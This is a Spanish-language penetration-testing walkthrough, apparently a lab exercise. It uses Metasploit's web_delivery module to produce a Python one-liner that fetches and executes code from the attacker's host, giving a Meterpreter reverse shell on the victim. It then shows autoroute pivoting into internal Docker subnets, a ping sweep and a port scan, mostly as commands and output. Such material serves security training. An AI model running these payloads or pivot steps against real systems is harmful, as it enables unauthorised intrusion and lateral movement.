Máquina atacante:

	msf > use exploit/multi/script/web_delivery
	msf exploit(multi/script/web_delivery) > setg lhost 172.31.255.129
	msf exploit(multi/script/web_delivery) > setg lport 1111
	msf exploit(multi/script/web_delivery) > run
	msf exploit(multi/script/web_delivery) > run
	[*] Exploit running as background job 0.

	[*] Started reverse TCP handler on 172.31.255.129:4444 
	[*] Using URL: http://172.31.255.129:1111/ZTPbgL
	[*] Server started.
	[*] Run the following command on the target machine:
	python -c "import sys;u=__import__('urllib'+{2:'',3:'.request'}[sys.version_info[0]],fromlist=('urlopen',));r=u.urlopen('http://172.31.255.129:1111/ZTPbgL');exec(r.read());"


Máquina victima:

	python -c "import sys;u=__import__('urllib'+{2:'',3:'.request'}[sys.version_info[0]],fromlist=('urlopen',));r=u.urlopen('http://172.31.255.129:1111/ZTPbgL');exec(r.read());"

Y ahora en nuestra maquina kali veremos aparecer la conexión:

	[*] Meterpreter session 1 opened (172.31.255.129:4444 -> 172.31.255.112:38712) at 2019-03-17 23:53:35 +0100
	

Ahora podemos ejecutar exploits de metasploit en la maquina victima. Para que nuestro metasploit que esta en nuestro Kali, pueda reconocer los rangos de red remotos, utilizamos el modulo autoroute, que enrutara automáticamente este tráfico vía la reverse shell abierta:


	msf exploit(multi/script/web_delivery) > use post/multi/manage/autoroute
	msf post(multi/manage/autoroute) > set session 1
	session => 1
	msf post(multi/manage/autoroute) > exploit

	[!] SESSION may not be compatible with this module.
	[*] Running module against vulnvm
	[*] Searching for subnets to autoroute.
	[*] Unable to get routes from session, trying interface list.
	[+] Route added to subnet 172.31.255.0/255.255.255.0 from enp0s3.
	[+] Route added to subnet 172.17.0.0/255.255.0.0 from docker0.
	[+] Route added to subnet 172.18.0.0/255.255.0.0 from br-c714e887a53b.
	[*] Post module execution completed

Ahora utilizamos el módulo de ping_sweep para descubrir las máquinas remotas:

	msf post(multi/manage/autoroute) > use post/multi/gather/ping_sweep
	msf post(multi/gather/ping_sweep) > set rhosts 172.18.0.0-255
	rhosts => 172.18.0.0-255
	msf post(multi/gather/ping_sweep) > set session 1
	session => 1
	msf post(multi/gather/ping_sweep) > exploit

	[*] Performing ping sweep for IP range 172.18.0.0-255
	[+]     172.18.0.2 host found
	[+]     172.18.0.1 host found
	[+]     172.18.0.3 host found
	[+]     172.18.0.4 host found

Y el módulo de port scan:

	msf auxiliary(scanner/portscan/tcp) >  use auxiliary/scanner/portscan/tcp
	msf auxiliary(scanner/portscan/tcp) > set rhosts 172.18.0.0-4
	rhosts => 172.18.0.0-4
	msf auxiliary(scanner/portscan/tcp) > set threads 10
	threads => 10
	msf auxiliary(scanner/portscan/tcp) > exploit

	[+] 172.18.0.1:           - 172.18.0.1:22 - TCP OPEN
	[+] 172.18.0.2:           - 172.18.0.2:80 - TCP OPEN
	[+] 172.18.0.4:           - 172.18.0.4:2021 - TCP OPEN
	[+] 172.18.0.3:           - 172.18.0.3:3306 - TCP OPEN
	[+] 172.18.0.1:           - 172.18.0.1:8000 - TCP OPEN
	[*] Scanned 1 of 5 hosts (20% complete)
	[*] Scanned 5 of 5 hosts (100% complete)
	[*] Auxiliary module execution completed
	msf auxiliary(scanner/portscan/tcp) > 
